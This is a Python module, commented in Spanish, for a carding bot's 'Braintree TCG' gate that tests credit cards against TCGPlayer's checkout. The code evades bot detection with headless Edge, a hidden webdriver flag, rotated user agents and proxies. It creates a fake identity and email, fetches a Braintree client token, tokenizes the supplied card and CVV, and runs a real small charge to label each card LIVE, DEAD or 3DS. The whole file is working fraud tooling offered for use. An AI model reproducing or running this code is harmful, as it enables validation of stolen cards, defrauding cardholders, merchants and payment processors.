"""
Gate Braintree — TCGPlayer — CHK PIRATAS
Sitio:   tcgplayer.com
Comando: /bt  |  /msbt

Flujo híbrido (Selenium Edge + requests):
  FASE 1 — Selenium/Edge (navegador real, bypassa bot-protection):
    1. GET  /product/617113/...              → cookies base de sesión
    2. POST /api/v2/cart/add                 → añadir producto al carrito  (JS fetch)
    3. GET  /cart                            → página HTML del carrito
    4. GET  /checkout/login?returnUrl=...    → página HTML pre-checkout
    5. POST /api/v2/checkout/guest-login     → email invitado → session token (JS fetch)
    6. GET  /api/checkout/payment/token      → clientToken Braintree ← CRÍTICO (JS fetch)

  FASE 2 — requests (cookies + token transferidos desde Selenium):
    7. POST payments.braintree-api.com/graphql → TokenizeCreditCard → nonce
    8. POST /api/v2/checkout/process-payment   → cargo real → LIVE/DEAD/3DS

Motivo: TCGPlayer usa protección anti-bot que bloquea el endpoint del token
cuando viene de requests puro. Selenium/Edge ejecuta JS real en modo headless,
obtiene el token sin problemas, y luego requests lo usa para los pasos pesados.
"""

import asyncio
import json
import random
import re
import string
import time
import uuid

import requests

from app.core.logging import get_logger
from app.modules.gates.base import BaseGate, CheckResult
from app.utils.fakeid import generate_fake_identity

logger = get_logger("gates.braintree_tcg")

# ── URLs ──────────────────────────────────────────────────────────────────────
BASE          = "https://www.tcgplayer.com"
PRODUCT_URL   = f"{BASE}/product/617113/one-piece-card-game-royal-blood-fighting-fish"
CART_HTML_URL = f"{BASE}/cart"
LOGIN_URL     = f"{BASE}/checkout/login?returnUrl=%2F%23%2Fcheckout"

CART_ADD_URL  = f"{BASE}/api/v2/cart/add"
GUEST_URL     = f"{BASE}/api/v2/checkout/guest-login"
PROCESS_URL   = f"{BASE}/api/v2/checkout/process-payment"
TOKEN_URL     = f"{BASE}/api/checkout/payment/token"

BT_GQL_URL = "https://payments.braintree-api.com/graphql"
BT_VERSION = "2019-01-01"

LISTING_ID = "8567813-7aa6b3d0"
SELLER_ID  = "7aa6b3d0"
PRODUCT_ID = "617113"

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36 Edg/136.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36 Edg/135.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36 Edg/136.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36 Edg/135.0.2523.116",
]
SEC_CH_UA = '"Not(A:Brand";v="8", "Chromium";v="136", "Microsoft Edge";v="136"'
_TOKEN_KEYS = ("clientToken", "client_token", "token", "braintreeToken", "authorization")

# ── Selenium / Edge availability ──────────────────────────────────────────────
# Se prueba el driver real al arrancar el modulo.
# Si Edge o msedgedriver no estan disponibles, cae a requests puro.
_SELENIUM_AVAILABLE = False
_WebDriverException  = Exception  # placeholder

try:
    from selenium import webdriver as _webdriver
    from selenium.webdriver.edge.options import Options as EdgeOptions
    from selenium.webdriver.edge.service import Service as EdgeService
    from selenium.common.exceptions import WebDriverException as _WebDriverException

    def _probe_edge() -> bool:
        opts = EdgeOptions()
        opts.add_argument("--headless=new")
        opts.add_argument("--no-sandbox")
        opts.add_argument("--disable-dev-shm-usage")
        opts.add_argument("--disable-gpu")
        try:
            drv = _webdriver.Edge(options=opts)
            drv.quit()
            return True
        except Exception as _e:
            logger.warning(f"[BT-TCG] Edge probe fallo: {_e} — usando requests puro")
            return False

    _SELENIUM_AVAILABLE = _probe_edge()
    if _SELENIUM_AVAILABLE:
        logger.info("[BT-TCG] Selenium/Edge disponible — modo hibrido activado")

except ImportError:
    logger.warning("[BT-TCG] Selenium no instalado — fallback a requests puro")


# ── Headers ───────────────────────────────────────────────────────────────────

def _nav(ua, ref, site="same-origin"):
    return {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "accept-language": "en-US,en;q=0.9",
        "cache-control": "max-age=0",
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": site,
        "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
        "user-agent": ua,
        "referer": ref,
    }


def _api(ua, ref, token=""):
    h = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "origin": BASE,
        "referer": ref,
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": ua,
        "x-requested-with": "XMLHttpRequest",
    }
    if token:
        h["authorization"] = f"Bearer {token}"
    return h


def _get_hdrs(ua, ref, token=""):
    h = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "en-US,en;q=0.9",
        "referer": ref,
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": ua,
    }
    if token:
        h["authorization"] = f"Bearer {token}"
    return h


# ── Helpers ───────────────────────────────────────────────────────────────────

def _random_email():
    user = "".join(random.choices(string.ascii_lowercase, k=9)) + str(random.randint(10, 999))
    domain = random.choice(["gmail.com", "yahoo.com", "outlook.com", "hotmail.com"])
    return f"{user}@{domain}"


def _extract_token(data):
    for key in _TOKEN_KEYS:
        val = data.get(key, "")
        if isinstance(val, str) and len(val) >= 80:
            return val

    def _dig(obj, depth=0):
        if depth > 4:
            return None
        if isinstance(obj, dict):
            for k, v in obj.items():
                if isinstance(v, str) and len(v) >= 80 and v.startswith("eyJ"):
                    return v
                found = _dig(v, depth + 1)
                if found:
                    return found
        if isinstance(obj, list):
            for item in obj:
                found = _dig(item, depth + 1)
                if found:
                    return found
        return None

    return _dig(data) or ""


def _parse_bt_errors(errors):
    if not errors:
        return "ERROR", "Braintree sin respuesta"
    msg = errors[0].get("message", "Unknown error")
    lower = msg.lower()
    if any(x in lower for x in ["3d secure", "3ds", "authentication required", "enrollment"]):
        return "3DS", msg
    for sig in ["insufficient funds", "do not honor", "card velocity exceeded",
                "incorrect cvc", "security code", "transaction not allowed",
                "restricted card", "pick up card", "withdrawal count limit", "activity limit"]:
        if sig in lower:
            return "LIVE", msg
    for sig in ["invalid card", "card number is invalid", "expired",
                "expiration date is invalid", "card type not supported", "lost card", "stolen card"]:
        if sig in lower:
            return "DEAD", msg
    return "DEAD", msg


def _parse_process(resp):
    if resp.get("success"):
        return "LIVE", f"Charged ✅ | TX: {resp.get('transactionId', '')}"
    err  = resp.get("error", "")
    code = resp.get("errorCode", "")
    proc = resp.get("processorResponseText", "")
    raw  = " | ".join(x for x in [err, code, proc] if x).strip()
    lower = raw.lower()
    if any(x in lower for x in ["authentication", "3d secure", "3ds", "requires_action"]):
        return "3DS", raw
    for sig in ["insufficient funds", "do not honor", "card velocity exceeded", "incorrect cvc",
                "transaction not allowed", "pick up", "restricted card",
                "withdrawal count limit exceeded", "activity limit exceeded",
                "security code is incorrect", "processor declined"]:
        if sig in lower:
            return "LIVE", raw
    return "DEAD", raw or "Declined"


# ── FASE 1-A: Selenium — obtener clientToken ──────────────────────────────────

def _selenium_get_token(email, ua, proxy_dict=None):
    """
    Abre Microsoft Edge headless, navega el flujo de TCGPlayer con JS fetch real,
    y extrae el clientToken de Braintree del endpoint protegido.

    Retorna: (client_token: str, session_token: str, cookies: dict)
    """
    options = EdgeOptions()
    options.add_argument("--headless=new")
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    options.add_argument("--disable-gpu")
    options.add_argument("--window-size=1280,900")
    options.add_argument(f"--user-agent={ua}")
    options.add_argument("--disable-blink-features=AutomationControlled")
    options.add_experimental_option("excludeSwitches", ["enable-automation"])
    options.add_experimental_option("useAutomationExtension", False)

    if proxy_dict:
        raw = proxy_dict.get("http") or proxy_dict.get("https") or ""
        if raw:
            clean = re.sub(r"https?://", "", raw)
            if "@" in clean:
                clean = clean.split("@", 1)[1]
            options.add_argument(f"--proxy-server={clean}")

    driver = None
    try:
        driver = _webdriver.Edge(options=options)
        # Quitar bandera webdriver (Edge también la expone)
        driver.execute_cdp_cmd(
            "Page.addScriptToEvaluateOnNewDocument",
            {"source": "Object.defineProperty(navigator,'webdriver',{get:()=>undefined})"},
        )

        # P1: cargar producto
        logger.debug("[BT-EDGE] P1: GET producto")
        driver.get(PRODUCT_URL)
        time.sleep(random.uniform(1.5, 2.5))

        # P2: add to cart via JS fetch (usa cookies del browser)
        logger.debug("[BT-EDGE] P2: Add to cart (JS fetch)")
        cart_resp = driver.execute_async_script("""
            var cb = arguments[arguments.length-1];
            fetch(arguments[0], {
                method:'POST',
                headers:{'accept':'application/json, text/plain, */*',
                         'content-type':'application/json',
                         'x-requested-with':'XMLHttpRequest'},
                body: JSON.stringify({listingId:arguments[1], quantity:1,
                                      sellerId:arguments[2], productId:arguments[3],
                                      condition:'Near Mint', language:'English'})
            }).then(r=>r.json()).then(cb).catch(e=>cb({error:e.toString()}));
        """, CART_ADD_URL, LISTING_ID, SELLER_ID, PRODUCT_ID)
        logger.debug(f"[BT-EDGE] cartResp={json.dumps(cart_resp)[:100]}")

        # P3: GET /cart
        logger.debug("[BT-EDGE] P3: GET /cart")
        driver.get(CART_HTML_URL)
        time.sleep(random.uniform(1.0, 1.8))

        # P4: GET /checkout/login
        logger.debug("[BT-EDGE] P4: GET /checkout/login")
        driver.get(LOGIN_URL)
        time.sleep(random.uniform(1.0, 1.5))

        # P5: guest-login via JS fetch
        logger.debug("[BT-EDGE] P5: Guest login (JS fetch)")
        guest_resp = driver.execute_async_script("""
            var cb = arguments[arguments.length-1];
            fetch(arguments[0], {
                method:'POST',
                headers:{'accept':'application/json, text/plain, */*',
                         'content-type':'application/json',
                         'x-requested-with':'XMLHttpRequest'},
                body: JSON.stringify({email:arguments[1], agreeToTerms:true, captchaToken:''})
            }).then(r=>r.json()).then(cb).catch(e=>cb({error:e.toString()}));
        """, GUEST_URL, email)
        session_token = (guest_resp or {}).get("sessionId", "")
        logger.debug(f"[BT-EDGE] sessionToken={'OK' if session_token else 'MISSING'}")

        # P6: GET clientToken via JS fetch — MISMO contexto de sesion del browser
        logger.debug("[BT-EDGE] P6: GET clientToken (JS fetch)")
        auth_header = f"Bearer {session_token}" if session_token else ""
        token_raw = driver.execute_async_script("""
            var cb = arguments[arguments.length-1];
            var url = arguments[0];
            var auth = arguments[1];
            var hdrs = {'accept':'application/json, text/plain, */*',
                        'x-requested-with':'XMLHttpRequest'};
            if (auth) hdrs['authorization'] = auth;
            fetch(url, {method:'GET', headers:hdrs})
                .then(r=>r.text())
                .then(cb)
                .catch(e=>cb('__error__:'+e.toString()));
        """, TOKEN_URL, auth_header)

        logger.debug(f"[BT-EDGE] tokenRaw={str(token_raw)[:200]}")

        client_token = ""
        if token_raw and not str(token_raw).startswith("__error__"):
            raw_text = str(token_raw).strip().strip('"')
            if raw_text.startswith("eyJ"):
                client_token = raw_text
            else:
                try:
                    client_token = _extract_token(json.loads(raw_text))
                except (json.JSONDecodeError, ValueError):
                    pass

        # Transferir cookies al dict para requests
        cookies = {c["name"]: c["value"] for c in driver.get_cookies()}
        logger.debug(f"[BT-EDGE] Cookies: {list(cookies.keys())}")
        logger.debug(f"[BT-EDGE] clientToken={'OK ' + client_token[:28] if client_token else 'MISSING'}")
        return client_token, session_token, cookies

    except Exception as e:
        logger.exception(f"[BT-EDGE] Error al abrir Edge: {type(e).__name__}: {e}")
        return "", "", {}
    finally:
        if driver:
            try:
                driver.quit()
            except Exception:
                pass


# ── FASE 1-B: requests puro (fallback sin Selenium) ───────────────────────────

def _requests_get_token(session, ua, email):
    r1 = session.get(PRODUCT_URL, headers=_nav(ua, BASE, site="none"), timeout=25)
    if r1.status_code not in (200, 301, 302, 304):
        return "", ""

    r2 = session.post(CART_ADD_URL, headers=_api(ua, PRODUCT_URL),
                      json={"listingId": LISTING_ID, "quantity": 1, "sellerId": SELLER_ID,
                            "productId": PRODUCT_ID, "condition": "Near Mint", "language": "English"},
                      timeout=20)
    try:
        cart_ok = r2.json().get("success")
    except (json.JSONDecodeError, ValueError):
        cart_ok = r2.status_code in (200, 201)
    if not cart_ok and r2.status_code not in (200, 201):
        return "", ""

    session.get(CART_HTML_URL, headers=_nav(ua, PRODUCT_URL), timeout=20)
    session.get(LOGIN_URL, headers=_nav(ua, CART_HTML_URL), timeout=20)

    r5 = session.post(GUEST_URL, headers=_api(ua, LOGIN_URL),
                      json={"email": email, "agreeToTerms": True, "captchaToken": ""}, timeout=20)
    try:
        session_token = r5.json().get("sessionId", "")
    except (json.JSONDecodeError, ValueError):
        session_token = ""

    client_token = ""
    r6 = session.get(TOKEN_URL, headers=_get_hdrs(ua, f"{BASE}/#/checkout/payment", session_token), timeout=25)
    if r6.status_code == 200:
        try:
            client_token = _extract_token(r6.json())
        except (json.JSONDecodeError, ValueError):
            raw = r6.text.strip().strip('"')
            if len(raw) >= 80 and raw.startswith("eyJ"):
                client_token = raw

    if not client_token:
        for fb in [f"{BASE}/api/v2/checkout/payment/token",
                   f"{BASE}/api/checkout/braintree/token",
                   f"{BASE}/api/v2/checkout/braintree/client-token"]:
            rfb = session.get(fb, headers=_get_hdrs(ua, f"{BASE}/#/checkout/payment", session_token), timeout=20)
            if rfb.status_code == 200:
                try:
                    client_token = _extract_token(rfb.json())
                except (json.JSONDecodeError, ValueError):
                    raw = rfb.text.strip().strip('"')
                    if len(raw) >= 80 and raw.startswith("eyJ"):
                        client_token = raw
            if client_token:
                break

    return client_token, session_token


# ── Función síncrona principal ────────────────────────────────────────────────

def _sync_check(cc, month, year, cvv):
    gate_name = "Braintree TCG"

    from app.services.proxy_manager import proxy_manager
    _proxy = proxy_manager.get_proxy() if proxy_manager.is_loaded else None
    proxy_dict = _proxy.as_dict if _proxy else None

    ua       = random.choice(USER_AGENTS)
    identity = generate_fake_identity("us")
    email    = _random_email()
    year_4   = f"20{year}" if len(year) == 2 else year

    try:
        # ── Preparar sesión requests ──────────────────────────────────────────
        session = requests.Session()
        if proxy_dict:
            session.proxies.update(proxy_dict)

        # ════════════════════════════════════════════════════════════════════
        # FASE 1: Obtener clientToken
        #   Selenium (preferido) → bypassa protección anti-bot de TCGPlayer
        #   Fallback → requests puro si Selenium no está disponible
        # ════════════════════════════════════════════════════════════════════
        client_token  = ""
        session_token = ""

        if _SELENIUM_AVAILABLE:
            logger.debug("[BT-TCG] FASE 1 → Selenium/Edge")
            client_token, session_token, sel_cookies = _selenium_get_token(email, ua, proxy_dict)
            # Transferir cookies reales del browser a la sesión requests
            if sel_cookies:
                for name, value in sel_cookies.items():
                    session.cookies.set(name, value, domain="www.tcgplayer.com")
                logger.debug(f"[BT-TCG] {len(sel_cookies)} cookies transferidas Edge → requests")
        else:
            logger.debug("[BT-TCG] FASE 1 → requests puro (Selenium/Edge no disponible)")
            client_token, session_token = _requests_get_token(session, ua, email)

        if not client_token:
            return CheckResult(
                status="ERROR",
                message="No se pudo obtener el clientToken de Braintree",
                gate_name=gate_name,
                response_raw="Selenium activo: sin token" if _SELENIUM_AVAILABLE else "requests: sin token",
                cc_bin=cc[:6],
            )

        logger.debug(f"[BT-TCG] ✅ clientToken: {client_token[:28]}...")

        # ════════════════════════════════════════════════════════════════════
        # FASE 2: requests — tokenizar CC y procesar pago
        # ════════════════════════════════════════════════════════════════════

        # ── P7: Braintree GraphQL → nonce ─────────────────────────────────────
        logger.debug("[BT-TCG] P7: Tokenize CC via Braintree GraphQL")
        r7 = requests.post(
            BT_GQL_URL,
            headers={
                "accept":            "application/json",
                "accept-language":   "en-US,en;q=0.9",
                "authorization":     f"Bearer {client_token}",
                "braintree-version": BT_VERSION,
                "content-type":      "application/json",
                "origin":            BASE,
                "referer":           BASE + "/",
                "user-agent":        ua,
                "sec-fetch-dest":    "empty",
                "sec-fetch-mode":    "cors",
                "sec-fetch-site":    "cross-site",
            },
            json={
                "query": (
                    "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {"
                    "  tokenizeCreditCard(input: $input) {"
                    "    paymentMethod { id details {"
                    "      ... on CreditCardDetails { bin last4 expirationMonth expirationYear }"
                    "    } } } }"
                ),
                "variables": {
                    "input": {
                        "creditCard": {
                            "number":          cc,
                            "expirationMonth": month.zfill(2),
                            "expirationYear":  year_4,
                            "cvv":             cvv,
                            "cardholderName":  identity["full_name"],
                            "billingAddress": {
                                "firstName":         identity["first_name"],
                                "lastName":          identity["last_name"],
                                "streetAddress":     identity["address"],
                                "locality":          identity["city"],
                                "region":            identity["state"],
                                "postalCode":        identity["zip_code"],
                                "countryCodeAlpha2": "US",
                            },
                        },
                        "options": {"validate": False},
                    }
                },
            },
            timeout=30,
        )
        try:
            bt_resp = r7.json()
        except (json.JSONDecodeError, ValueError):
            return CheckResult(status="ERROR",
                               message=f"Respuesta inválida de Braintree GraphQL (HTTP {r7.status_code})",
                               gate_name=gate_name, response_raw=r7.text[:200], cc_bin=cc[:6])

        if "errors" in bt_resp:
            s, m = _parse_bt_errors(bt_resp["errors"])
            return CheckResult(status=s, message=m, gate_name=gate_name,
                               response_raw=json.dumps(bt_resp)[:400], cc_bin=cc[:6])

        try:
            nonce = bt_resp["data"]["tokenizeCreditCard"]["paymentMethod"]["id"]
        except (KeyError, TypeError):
            return CheckResult(status="ERROR", message="Braintree no devolvió nonce",
                               gate_name=gate_name, response_raw=json.dumps(bt_resp)[:400], cc_bin=cc[:6])
        logger.debug(f"[BT-TCG] nonce={nonce[:22]}...")

        # ── P8: process-payment ────────────────────────────────────────────────
        logger.debug("[BT-TCG] P8: Process payment")
        time.sleep(random.uniform(0.5, 1.2))
        r8 = session.post(
            PROCESS_URL,
            headers=_api(ua, f"{BASE}/#/checkout/payment", session_token),
            json={
                "paymentMethodNonce": nonce,
                "deviceData":        json.dumps({"correlation_id": str(uuid.uuid4())}),
                "amount":            "1.55",
                "currency":          "USD",
                "billingAddress": {
                    "firstName":  identity["first_name"],
                    "lastName":   identity["last_name"],
                    "address":    identity["address"],
                    "city":       identity["city"],
                    "state":      identity["state"],
                    "postalCode": identity["zip_code"],
                    "country":    "US",
                },
                "cartItems": [{"listingId": LISTING_ID, "quantity": 1, "price": "0.05"}],
            },
            timeout=35,
        )
        try:
            final = r8.json()
        except (json.JSONDecodeError, ValueError):
            return CheckResult(status="ERROR",
                               message=f"Respuesta inesperada al procesar pago (HTTP {r8.status_code})",
                               gate_name=gate_name, response_raw=r8.text[:300], cc_bin=cc[:6])

        status, message = _parse_process(final)
        return CheckResult(status=status, message=message, gate_name=gate_name,
                           response_raw=json.dumps(final)[:400], cc_bin=cc[:6])

    except requests.exceptions.Timeout:
        return CheckResult(status="ERROR", message="Connection timeout.",
                           gate_name=gate_name, response_raw="Timeout", cc_bin=cc[:6])
    except requests.exceptions.ConnectionError as e:
        return CheckResult(status="ERROR", message=f"Connection error: {str(e)[:80]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])
    except requests.exceptions.RequestException as e:
        return CheckResult(status="ERROR", message=f"Network error: {str(e)[:100]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])
    except Exception as e:
        logger.exception(f"[BT-TCG] Error inesperado: {e}")
        return CheckResult(status="ERROR", message=f"{type(e).__name__}: {str(e)[:80]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])


# ── Clase del gate ────────────────────────────────────────────────────────────

class BraintreeGate(BaseGate):
    @property
    def name(self) -> str:
        return "Braintree TCG"

    @property
    def command(self) -> str:
        return "bt"

    async def check(self, cc: str, month: str, year: str, cvv: str) -> CheckResult:
        return await asyncio.to_thread(_sync_check, cc, month, year, cvv)